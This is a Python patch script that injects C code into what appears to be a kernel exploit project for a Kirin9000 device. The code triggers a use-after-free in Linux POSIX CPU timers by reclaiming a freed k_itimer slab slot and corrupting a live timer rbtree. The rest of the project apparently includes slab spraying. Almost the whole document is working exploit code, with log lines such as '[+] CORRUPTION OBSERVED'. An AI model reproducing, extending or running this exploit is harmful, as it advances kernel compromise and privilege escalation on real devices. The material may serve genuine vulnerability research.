p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

# ---- route 1: reuse-in-place UAF demonstration ---------------------------
demo = r'''
/* ------------------------------------------------------------------------
 * Route 1 -- demonstrate the UAF without any page reclaim.
 *
 * The victim k_itimer is freed through call_rcu; its slot then sits on
 * posix_timers_cache's freelist.  Allocating a fresh CLOCK_THREAD_CPUTIME_ID
 * timer right afterwards very likely lands on that same slot (LIFO), and arming
 * it puts *real* rbtree pointers into the very node the stale timerqueue_del()
 * is going to erase.  Reaping the held zombie then makes the kernel erase a node
 * that belongs to a different tree -- and cleanup_timerqueue() additionally does
 * "((struct cpu_timer *)node)->head = NULL" and "node->pc = node" on our live
 * timer.
 *
 * Observable, without any kernel log: a set of per-thread CPU timers with
 * distinct sival_int values must each deliver exactly one RT signal.  If the
 * tree got corrupted, either an id is missing / duplicated, or the kernel
 * notices on the way out (WARN_ON_ONCE(RB_EMPTY_NODE) in timerqueue_del, which
 * panics this device if panic_on_warn is set) -- in that case the run ends with
 * a reboot, which is just as much a positive.
 * ---------------------------------------------------------------------- */
#define REUSE_MAX 32
static volatile sig_atomic_t g_rt_seen[REUSE_MAX];
static timer_t g_rt[REUSE_MAX];
static volatile int g_rt_ready, g_rt_burn;

static void rt_handler(int sig, siginfo_t *si, void *uc)
{
    int id = si->si_value.sival_int;
    (void)sig;
    (void)uc;
    if (id >= 0 && id < REUSE_MAX)
        g_rt_seen[id]++;
}

struct reuse_arg { int n; int ms; };

static void *reuse_thread(void *arg)
{
    struct reuse_arg *a = arg;
    struct sigevent ev;
    struct itimerspec its;
    struct timespec t0, t1;
    int made = 0;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_SIGNAL;
    ev.sigev_signo = SIGRTMIN + 2;
    for (int i = 0; i < a->n && i < REUSE_MAX; i++) {
        ev.sigev_value.sival_int = i;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &g_rt[i]) != 0) {
            logf_("  [!] reuse timer_create[%d]: %d\n", i, errno);
            break;
        }
        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = (long)a->ms * 1000000L;
        if (timer_settime(g_rt[i], 0, &its, NULL) != 0) {
            logf_("  [!] reuse timer_settime[%d]: %d\n", i, errno);
            break;
        }
        made++;
    }
    logf_("  reuse: %d per-thread CPU timers armed (reused slot hopefully)\n",
          made);
    g_rt_ready = 1;

    while (!g_rt_burn)
        sched_yield();
    /* burn our own CPU time so the timers actually expire */
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        volatile unsigned long x = 0;
        for (int i = 0; i < 200000; i++)
            x += (unsigned long)i;
        clock_gettime(CLOCK_MONOTONIC, &t1);
        if ((t1.tv_sec - t0.tv_sec) * 1000 +
            (t1.tv_nsec - t0.tv_nsec) / 1000000 > 1500)
            break;
    }
    return NULL;
}
'''

s = s.replace('/* ---------------- one round ---------------- */', demo + '\n/* ---------------- one round ---------------- */')

# hook into run_round right after the zombie is held
s = s.replace('''    logf_("round%d: zombie held (killed), draining + spraying\\n", idx);

    if (cfg->dry) {''',
'''    logf_("round%d: zombie held (killed)\\n", idx);

    if (cfg->demo_reuse) {
        struct sigaction sa;
        pthread_t th;
        struct reuse_arg ra;
        int total = 0, missing = 0, dup = 0;

        memset(&sa, 0, sizeof(sa));
        sa.sa_flags = SA_SIGINFO;
        sa.sa_sigaction = rt_handler;
        sigemptyset(&sa.sa_mask);
        sigaction(SIGRTMIN + 2, &sa, NULL);

        /* let k_itimer_rcu_free() put the victim slot back on the freelist */
        usleep(250000);

        ra.n = cfg->reuse_n;
        ra.ms = cfg->reuse_ms;
        if (pthread_create(&th, NULL, reuse_thread, &ra) != 0) {
            logf_("  [!] reuse thread failed\\n");
            waitpid(c, &st, 0);
            return 2;
        }
        while (!g_rt_ready)
            sched_yield();

        /* reap -> release_task -> cleanup_timerqueue() erases the stale node,
         * which is now a live node of the reuse thread's tree */
        logf_("round%d: reaping (erase fires on a live node)\\n", idx);
        waitpid(c, &st, 0);

        g_rt_burn = 1;
        pthread_join(th, NULL);
        usleep(300000);

        for (int i = 0; i < cfg->reuse_n && i < REUSE_MAX; i++) {
            total += (int)g_rt_seen[i];
            if (g_rt_seen[i] == 0)
                missing++;
            else if (g_rt_seen[i] > 1)
                dup++;
        }
        logf_("round%d: signals total=%d missing=%d duplicated=%d\\n", idx,
              total, missing, dup);
        logf_("round%d: %s\\n", idx,
              (missing || dup) ? "[+] CORRUPTION OBSERVED (UAF reproduced)"
                               : "[-] all timers fired exactly once");
        /* the reuse thread's tqhead is now the interesting thing: exit so the
         * kernel walks it (a WARN here panics the device if panic_on_warn) */
        logf_("round%d: exiting to make the kernel walk the corrupted tree\\n",
              idx);
        fflush(stderr);
        return 2;
    }

    if (cfg->dry) {''')

s = s.replace('''    int pushers;       /* timers allocated after the victim to fill its slab */''',
              '''    int pushers;       /* timers allocated after the victim to fill its slab */
    int demo_reuse;    /* route 1: reuse the freed slot in place and observe */
    int reuse_n;
    int reuse_ms;''')
s = s.replace('''    cfg.pushers = 29;''', '''    cfg.pushers = 29;
    cfg.demo_reuse = 0;
    cfg.reuse_n = 8;
    cfg.reuse_ms = 3;''')
s = s.replace('''        else if (!strcmp(argv[i], "--pushers") && i + 1 < argc)''',
              '''        else if (!strcmp(argv[i], "--demo-reuse"))
            cfg.demo_reuse = 1;
        else if (!strcmp(argv[i], "--reuse-n") && i + 1 < argc)
            cfg.reuse_n = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--reuse-ms") && i + 1 < argc)
            cfg.reuse_ms = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--pushers") && i + 1 < argc)''')
s = s.replace('''    if (!target && !cfg.dry) {''', '''    if (!target && !cfg.dry && !cfg.demo_reuse) {''')

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
